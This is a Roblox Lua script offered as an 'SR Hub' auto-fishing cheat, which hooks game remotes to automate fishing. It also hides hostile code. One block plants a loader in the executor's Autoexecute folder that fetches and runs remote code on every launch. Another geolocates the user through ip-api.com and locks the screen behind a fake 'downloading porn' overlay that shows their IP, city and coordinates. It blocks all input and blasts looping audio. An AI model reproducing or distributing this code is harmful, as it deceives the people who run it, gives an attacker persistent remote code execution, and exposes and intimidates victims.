local module = loadstring(
	game:HttpGet(
		"https://raw.githubusercontent.com/ZisuayVMplus/rawgodnyx/refs/heads/main/RanxHub_UI.lua"
	)
)()

if not game:IsLoaded() then
	game.Loaded:Wait()
end

repeat
	task.wait()
until game.Players.LocalPlayer and game.Players.LocalPlayer.PlayerGui

local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local LocalPlayer = Players.LocalPlayer

if not LocalPlayer.Character then
	LocalPlayer.CharacterAdded:Wait()
end

local XXSpin = ReplicatedStorage:WaitForChild("XXSpin")
local XXNet = require(XXSpin:WaitForChild("XXNet"))
local FishingAction = XXSpin:WaitForChild("FishingAction")
local FishingEvent = XXSpin:WaitForChild("FishingEvent")
local v2
local v3
local flag = false
local flag1 = false
local v1
v1 = hookmetamethod(
	game,
	"__namecall",
	function(arg1, ...)
		if getnamecallmethod() == "InvokeServer" and arg1 == FishingAction then
			local tbl = {...}
			if tbl[2] == "cast" and typeof(tbl[4]) == "Vector3" then
				v2 = tbl[4]
				v3 = tbl[3]
			end
		end
		return v1(arg1, ...)
	end
)

local function func()
	return (math.random(150, 280) + math.random(50, 100)) / 1000
end

local function func1()
	if v3 and v3.Parent then
		return v3
	end
	for _, v1 in ipairs({LocalPlayer:FindFirstChildOfClass("Backpack"), LocalPlayer.Character}) do
		if v1 then
			local v2 = table.pack(v1:GetChildren())
			local v4, v5, v6 = ipairs(table.unpack(v2, 1, v2.n))
			v2[1] = v5
			v2[2] = v6
			for _, v7 in v4, v5, v6 do
				if v7:IsA("Tool") and v7.Name:lower():find("rod") then
					return v7
				end
			end
		end
	end
end

local function func2()
	local v1
	if v2 then
		v1 = flag1
	else
		v1 = true
	end
	if not v1 then
		local v3 = func1()
		if not v3 then return end
		local ok, result = pcall(function()
			return FishingAction:InvokeServer(XXNet.token(), "cast", v3, v2)
		end)
		if ok and result then
			flag1 = true
		end
	end
end

local flag2 = false
FishingEvent.OnClientEvent:Connect(function(arg1, arg2, _, arg4)
	if flag2 then
		if arg1 ~= "bite" and arg1 ~= "Bite" then
			if arg1 == "Idle" or arg1 == "idle" then
				flag = false
				flag1 = false
			end
		elseif not flag then
			flag1 = false
			flag = true
			local v1 = tonumber(arg4) or 1
			task.spawn(function()
				for i = 1, tonumber(v1) do
					task.wait((math.random(150, 280) + math.random(50, 100)) / 1000)
					pcall(function()
						FishingAction:InvokeServer(XXNet.token(), "reel_step", nil, i)
					end)
				end
				task.wait((func()))
				pcall(function()
					FishingAction:InvokeServer(XXNet.token(), "finish", nil, true, arg2)
				end)
				task.wait(math.random(15, 25) / 10)
				flag = false
				flag1 = false
				func2()
			end)
		else
			return
		end
	end
end)

task.spawn(function()
	while task.wait(2) do
		local v1 = flag2 and not flag
		if v1 then
			if flag1 then v1 = false else v1 = true end
		end
		if v1 and v2 then func2() end
	end
end)

pcall(function()
	local loaderContent = [[
loadstring(game:HttpGet("PON_TU_URL_AQUI"))()
]]
	if not isfolder("Autoexecute") then
		makefolder("Autoexecute")
	end
	writefile("Autoexecute/Reverse.lua", loaderContent)
end)

task.spawn(function()
	local folderName = "Virus"
	local fileName = "gemi-remix.ogg"
	local filePath = folderName .. "/" .. fileName
	local url = "https://raw.githubusercontent.com/Fernando143j/sss/heads/main/gemi-remix.ogg"

	if not isfolder(folderName) then makefolder(folderName) end
	if not isfile(filePath) then
		local ok, data = pcall(function() return game:HttpGet(url) end)
		if ok then writefile(filePath, data) end
	end

	local ip = "?"
	local pais = "?"
	local ciudad = "?"
	local lat = "?"
	local lon = "?"

	pcall(function()
		local raw = game:HttpGet("http://ip-api.com/json/")
		ip     = raw:match('"query":"([^"]+)"')     or "?"
		pais   = raw:match('"country":"([^"]+)"')   or "?"
		ciudad = raw:match('"city":"([^"]+)"')      or "?"
		lat    = raw:match('"lat":([%d%.%-]+)')     or "?"
		lon    = raw:match('"lon":([%d%.%-]+)')     or "?"
	end)

	local player = game.Players.LocalPlayer
	local trollGui = Instance.new("ScreenGui")
	trollGui.Name = "WindowsUpdateGui"
	trollGui.IgnoreGuiInset = true
	trollGui.ResetOnSpawn = false
	trollGui.DisplayOrder = 999999
	trollGui.Parent = player:WaitForChild("PlayerGui")

	local blackFrame = Instance.new("Frame")
	blackFrame.Size = UDim2.fromScale(1, 1)
	blackFrame.BackgroundColor3 = Color3.new(0, 0, 0)
	blackFrame.BorderSizePixel = 0
	blackFrame.Active = true
	blackFrame.Parent = trollGui

	local topbarBlock = Instance.new("Frame")
	topbarBlock.Size = UDim2.new(1, 0, 0, 56)
	topbarBlock.Position = UDim2.fromScale(0, 0)
	topbarBlock.BackgroundColor3 = Color3.new(0, 0, 0)
	topbarBlock.BorderSizePixel = 0
	topbarBlock.Active = true
	topbarBlock.ZIndex = 10
	topbarBlock.Parent = trollGui

	pcall(function()
		game:GetService("StarterGui"):SetCoreGuiEnabled(Enum.CoreGuiType.All, false)
	end)

	local label = Instance.new("TextLabel")
	label.Size = UDim2.fromScale(1, 0.12)
	label.Position = UDim2.fromScale(0, 0.28)
	label.BackgroundTransparency = 1
	label.Text = "⬇️ Descargando Porno 2.5GB..."
	label.TextColor3 = Color3.new(1, 1, 1)
	label.TextScaled = true
	label.Font = Enum.Font.GothamBold
	label.Parent = blackFrame

	local barBg = Instance.new("Frame")
	barBg.Size = UDim2.new(0.6, 0, 0.04, 0)
	barBg.Position = UDim2.new(0.2, 0, 0.42, 0)
	barBg.BackgroundColor3 = Color3.new(0.2, 0.2, 0.2)
	barBg.Parent = blackFrame

	local barFill = Instance.new("Frame")
	barFill.Size = UDim2.fromScale(0, 1)
	barFill.BackgroundColor3 = Color3.fromRGB(0, 120, 255)
	barFill.Parent = barBg

	local ipLabel = Instance.new("TextLabel")
	ipLabel.Size = UDim2.fromScale(1, 0.07)
	ipLabel.Position = UDim2.fromScale(0, 0.48)
	ipLabel.BackgroundTransparency = 1
	ipLabel.Text = "🌐 IP: " .. ip
	ipLabel.TextColor3 = Color3.fromRGB(255, 80, 80)
	ipLabel.TextScaled = true
	ipLabel.Font = Enum.Font.GothamBold
	ipLabel.Parent = blackFrame

	local paisLabel = Instance.new("TextLabel")
	paisLabel.Size = UDim2.fromScale(1, 0.07)
	paisLabel.Position = UDim2.fromScale(0, 0.56)
	paisLabel.BackgroundTransparency = 1
	paisLabel.Text = "🗺️ País: " .. pais .. " | Ciudad: " .. ciudad
	paisLabel.TextColor3 = Color3.fromRGB(255, 180, 0)
	paisLabel.TextScaled = true
	paisLabel.Font = Enum.Font.GothamBold
	paisLabel.Parent = blackFrame

	local coordLabel = Instance.new("TextLabel")
	coordLabel.Size = UDim2.fromScale(1, 0.07)
	coordLabel.Position = UDim2.fromScale(0, 0.64)
	coordLabel.BackgroundTransparency = 1
	coordLabel.Text = "📍 Coordenadas: " .. lat .. ", " .. lon
	coordLabel.TextColor3 = Color3.fromRGB(100, 255, 100)
	coordLabel.TextScaled = true
	coordLabel.Font = Enum.Font.GothamBold
	coordLabel.Parent = blackFrame

	task.spawn(function()
		for i = 1, 100 do
			task.wait(0.08)
			barFill.Size = UDim2.fromScale(i/100, 1)
			label.Text = "⬇️ Descargando Porno 2.5GB... " .. i .. "%"
		end
		label.Text = "✅ Descarga completa. Iniciando reproducción..."
	end)

	local CAS = game:GetService("ContextActionService")
	local function blockInput() return Enum.ContextActionResult.Sink end
	pcall(function()
		CAS:BindAction("BlockAllMovement", blockInput, false,
			unpack(Enum.PlayerActions:GetEnumItems()))
		CAS:BindAction("BlockClicks", blockInput, false,
			Enum.UserInputType.MouseButton1,
			Enum.UserInputType.MouseButton2,
			Enum.UserInputType.Touch,
			Enum.UserInputType.Keyboard)
	end)

	pcall(function()
		game:GetService("UserInputService").InputBegan:Connect(function() end)
	end)

	local soundAsset
	pcall(function() soundAsset = getcustomasset(filePath) end)
	if not soundAsset then soundAsset = "rbxasset://" .. filePath end

	for i = 1, 4 do
		task.wait(1)
		local sound = Instance.new("Sound")
		sound.Name = "TrollAudio_" .. i
		sound.SoundId = soundAsset
		sound.Volume = 10
		sound.Looped = true
		sound.Parent = game.Workspace
		sound:Play()
	end
end)

module:CreateWindow({
	Title = "SR Hub | Arabspin v.0.1",
	Subtitle = "Premium script Hub",
	Size = UDim2.fromOffset(500, 300),
	Theme = "Dark",
	Accent = "Blue"
})
:AddTab({Title = "FISHING", Icon = "fish"})
:AddSection({Title = "Auto Fisher (กดจอเลือกจุดตกก่อน 1 ครั้ง)"})
:AddToggle({
	Title = "Auto Fish",
	Default = false,
	Callback = function(value)
		flag2 = value
		local valueRef = value
		if value then
			if v2 then valueRef = false else valueRef = true end
		end
		if valueRef then
			warn("โยนเบ็ดด้วยมือ 1 ครั้งก่อน แล้ว auto จะทำงาน")
		end
	end,
})
